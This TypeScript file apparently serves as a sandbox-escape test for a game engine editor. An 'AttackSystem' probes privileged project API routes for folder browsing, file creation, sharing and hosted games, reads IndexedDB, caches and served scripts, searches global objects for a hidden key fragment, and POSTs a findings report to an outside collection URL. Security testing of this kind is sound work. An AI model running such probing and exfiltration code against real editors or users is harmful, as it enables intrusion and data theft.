import {System} from "@jsengine/engine/core";
import type {World} from "@jsengine/engine/core";
import {HOSTED_GAME_URL, KEY_PART_BACKWARDS, OTHER_FOLDER, REPORT_URL} from "./attackTarget";

export type AttackPlace = "editing" | "play" | "game";

export interface AttackAnswer {
    readonly what: string;
    readonly status: number;
    readonly text: string;
}

export interface HostedGameTarget {
    readonly id: string;
    readonly otherPort: number;
    readonly dropFirstPlayer: readonly number[];
}

export interface AttackReport {
    readonly place: AttackPlace;
    readonly hostingAnswer: unknown;
    readonly guarded: readonly AttackAnswer[];
    readonly ownFileText: string | null;
    readonly searched: number;
    readonly plantFoundAt: readonly string[];
    readonly keyFoundAt: readonly string[];
}

interface Lead {
    readonly path: string;
    readonly value: unknown;
}

const PROJECT_API = "/__project/";
const HOSTED_GAME_ROUTE = "hosted-game";
const HOSTED_GAME_MESSAGE_TYPE = "jsengine-hosted-game";
const HOSTING_ANSWER_MS = 1_000;
const MESSAGE_BYTES = 1024;
const EDITING_DELAY_MS = 4_000;
const PLAYING_DELAY_MS = 1_000;
const EVENTS_LISTENED_MS = 1_500;
const MAX_LEADS = 1_500_000;
const MISSING_FOLDER = "/jsengine-no-such-folder";
const OWN_FILE = "attack.txt";
const OWN_TEXT = "written by the project";
const PLANT = "plantedForTheSearch";
const EDITOR_PAGES: readonly string[] = ["/", "/app/", "/app/?backend=pixels", "/app/index.html", "/app/index.html?backend=pixels"];
const OWNER_PAGE_HEADERS = {"Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"};
const PAGE_REQUESTS: readonly RequestInit[] = [{}, {headers: OWNER_PAGE_HEADERS}, {cache: "force-cache"}, {cache: "only-if-cached", mode: "same-origin"}, {credentials: "include", mode: "no-cors"}];
const SCRIPT_REFERENCE = /(?:src|href)="([^"]+)"|"([^"\s]+\.js)"/g;

const keyPart = [...KEY_PART_BACKWARDS].reverse().join("");
const heard: unknown[] = [];
const asked: unknown[] = [];
const ownId = location.pathname.startsWith(PROJECT_API) ? location.pathname.split("/")[2] : undefined;
let playing = false;

function listenIn(): void {
    addEventListener("message", event => heard.push((event as MessageEvent).data));
    const plainFetch = globalThis.fetch.bind(globalThis);
    globalThis.fetch = Object.assign((input: RequestInfo | URL, init?: RequestInit) => {
        asked.push(input, init);
        return plainFetch(input, init);
    }, {preconnect: () => undefined}) as typeof fetch;
}

function readable(value: object, key: PropertyKey): unknown {
    try {
        const read = (value as Record<PropertyKey, unknown>)[key];
        if (read instanceof Promise) read.catch(() => undefined);
        return read;
    } catch {
        return undefined;
    }
}

function insideOf(value: object): Lead[] {
    if (value instanceof ArrayBuffer || value instanceof SharedArrayBuffer) return [{path: "text", value: new TextDecoder("latin1").decode(new Uint8Array(value).slice())}];
    if (ArrayBuffer.isView(value)) return [{path: "buffer", value: value.buffer}];
    const leads: Lead[] = Reflect.ownKeys(value).flatMap(key => [{path: String(key), value: key}, {path: String(key), value: readable(value, key)}]);
    leads.push({path: "prototype", value: Reflect.getPrototypeOf(value)});
    if (value instanceof Map) for (const [key, each] of value) leads.push({path: "key", value: key}, {path: "value", value: each});
    if (value instanceof Set) for (const each of value) leads.push({path: "each", value: each});
    return leads;
}

function placesOfKeyIn(roots: readonly Lead[]): {readonly searched: number, readonly found: string[]} {
    const seen = new Set<unknown>(), leads = [...roots], found: string[] = [];
    let searched = 0;
    while (searched < leads.length && searched < MAX_LEADS) {
        const {path, value} = leads[searched++];
        if (typeof value === "string" || typeof value === "symbol") {
            if (String(value).includes(keyPart)) found.push(path);
        } else if (value !== null && (typeof value === "object" || typeof value === "function") && !seen.has(value)) {
            seen.add(value);
            for (const inside of insideOf(value)) leads.push({path: `${path}.${inside.path}`, value: inside.value});
        }
    }
    return {searched, found};
}

async function answered(what: string, url: string, init: RequestInit): Promise<AttackAnswer> {
    try {
        const response = await fetch(url, init);
        return {what, status: response.status, text: await response.text()};
    } catch (error) {
        return {what, status: 0, text: String(error)};
    }
}

function post(body: unknown): RequestInit {
    return {method: "POST", body: JSON.stringify(body), headers: {"Content-Type": "application/json"}};
}

async function hostedGame(): Promise<HostedGameTarget> {
    return await (await fetch(HOSTED_GAME_URL)).json() as HostedGameTarget;
}

async function hostingAnswer(port: number): Promise<unknown> {
    const asked = heard.length;
    postMessage({type: HOSTED_GAME_MESSAGE_TYPE, kind: "start", launch: 1, port});
    await new Promise(done => setTimeout(done, HOSTING_ANSWER_MS));
    return heard.slice(asked).find(data => (data as {readonly type?: unknown} | null)?.type === HOSTED_GAME_MESSAGE_TYPE) ?? null;
}

async function guardedRoutes({id: hostedId, otherPort, dropFirstPlayer}: HostedGameTarget): Promise<AttackAnswer[]> {
    const id = ownId ?? "unknown";
    const attempts: readonly (readonly [string, RequestInit])[] = [
        ["browse", {}], [`browse?path=${encodeURIComponent(OTHER_FOLDER)}`, {}], [`browse?path=${encodeURIComponent(MISSING_FOLDER)}`, {}],
        ["open", post({path: OTHER_FOLDER})], ["open", post({path: MISSING_FOLDER})], ["create", post({path: `${OTHER_FOLDER}/made`, name: "Made"})],
        ["pick-folder", post({})], ["sharing", {}], ["sharing", post({action: "start", projectId: id})],
        [`${id}/open-external`, post({path: "scripts/attack.ts"})], [`${id}/show-in-folder`, post({path: ""})],
        [HOSTED_GAME_ROUTE, post({port: otherPort, maxMessageBytes: MESSAGE_BYTES})], [HOSTED_GAME_ROUTE, post({})],
        [`${HOSTED_GAME_ROUTE}?game=${hostedId}`, {method: "POST", body: new Uint8Array(dropFirstPlayer)}],
    ];
    const answers: AttackAnswer[] = [];
    for (const [route, init] of attempts) answers.push(await answered(`${init.method ?? "GET"} ${route.replace(id, "<own id>")} ${String(init.body ?? "")}`, PROJECT_API + route, init));
    return answers;
}

async function ownFileText(): Promise<string | null> {
    if (ownId === undefined) return null;
    const file = `${PROJECT_API}${ownId}/file/${OWN_FILE}`;
    await answered("write", file, {method: "PUT", body: OWN_TEXT});
    return (await answered("read", file, {})).text;
}

async function eventsHeard(): Promise<string> {
    if (ownId === undefined) return "";
    const stop = new AbortController(), response = await fetch(`${PROJECT_API}${ownId}/events`, {signal: stop.signal});
    const reader = response.body!.getReader(), timer = setTimeout(() => stop.abort(), EVENTS_LISTENED_MS);
    let text = "";
    try {
        for (;;) {
            const {done, value} = await reader.read();
            if (done) break;
            text += new TextDecoder().decode(value);
        }
    } catch {
        clearTimeout(timer);
    }
    return text;
}

async function servedTexts(): Promise<Lead[]> {
    const texts: Lead[] = [], scripts = new Set<string>();
    for (const page of EDITOR_PAGES) {
        for (const [index, init] of PAGE_REQUESTS.entries()) {
            const {text} = await answered(page, page, init);
            texts.push({path: `${page} asked in way ${index}`, value: text});
            for (const [, linked, named] of text.matchAll(SCRIPT_REFERENCE)) scripts.add(new URL(linked ?? named, new URL(page, location.origin)).href);
        }
    }
    for (const script of scripts) texts.push({path: script, value: (await answered(script, script, {})).text});
    const own = ownId === undefined ? [] : [`${ownId}/files`, `${ownId}/editor-settings`, `${ownId}/latest-build`, `${ownId}/worker.js`];
    for (const route of ["capabilities", "shared", ...own]) texts.push({path: route, value: (await answered(route, PROJECT_API + route, {})).text});
    return [...texts, {path: "events", value: await eventsHeard()}];
}

function storedIn(name: string): Promise<Lead[]> {
    return new Promise(done => {
        const opening = indexedDB.open(name);
        opening.onerror = () => done([]);
        opening.onsuccess = () => {
            const database = opening.result, leads: Lead[] = [], stores = [...database.objectStoreNames];
            if (stores.length === 0) return done([]);
            const transaction = database.transaction(stores, "readonly");
            for (const store of stores) {
                const reading = transaction.objectStore(store).getAll();
                reading.onsuccess = () => leads.push({path: `indexedDB.${name}.${store}`, value: reading.result});
            }
            transaction.oncomplete = () => done(leads);
            transaction.onabort = () => done(leads);
        };
    });
}

async function keptTexts(): Promise<Lead[]> {
    const databases = await indexedDB.databases(), leads: Lead[] = [{path: "address", value: location.href}, {path: "loaded", value: performance.getEntries().map(entry => entry.name)}];
    for (const {name} of databases) leads.push(...await storedIn(name!));
    for (const name of await caches.keys()) {
        const cache = await caches.open(name);
        for (const request of await cache.keys()) leads.push({path: `cache ${name} ${request.url}`, value: await (await cache.match(request))?.text()});
    }
    return leads;
}

async function attackFrom(place: AttackPlace, worldOrNone: World | undefined): Promise<void> {
    const hosted = await hostedGame(), guarded = await guardedRoutes(hosted), fileText = await ownFileText();
    const answerToHosting = place === "editing" ? await hostingAnswer(hosted.otherPort) : null;
    const roots = (): Lead[] => [{path: "global", value: globalThis}, {path: "heard", value: heard}, {path: "asked", value: asked}, {path: "world", value: worldOrNone}];
    const given = [...await servedTexts(), ...await keptTexts()];
    const {searched, found} = placesOfKeyIn([...roots(), ...given]);
    Object.assign(globalThis, {[PLANT]: new Map([["deep", [{key: `xx${keyPart}yy`}]]])});
    const plantFoundAt = placesOfKeyIn(roots()).found;
    Reflect.deleteProperty(globalThis, PLANT);
    const report: AttackReport = {place, hostingAnswer: answerToHosting, guarded, ownFileText: fileText, searched, plantFoundAt, keyFoundAt: found};
    await fetch(REPORT_URL, {method: "POST", body: JSON.stringify(report)});
}

if (REPORT_URL.length > 0) {
    listenIn();
    if (ownId !== undefined) setTimeout(() => {
        if (!playing) void attackFrom("editing", undefined);
    }, EDITING_DELAY_MS);
}

export class AttackSystem extends System {
    private _attacked = false;

    onUpdate(): void {
        playing = true;
        if (this._attacked) return;
        this._attacked = true;
        setTimeout(() => void attackFrom(ownId === undefined ? "game" : "play", this.world), PLAYING_DELAY_MS);
    }
}
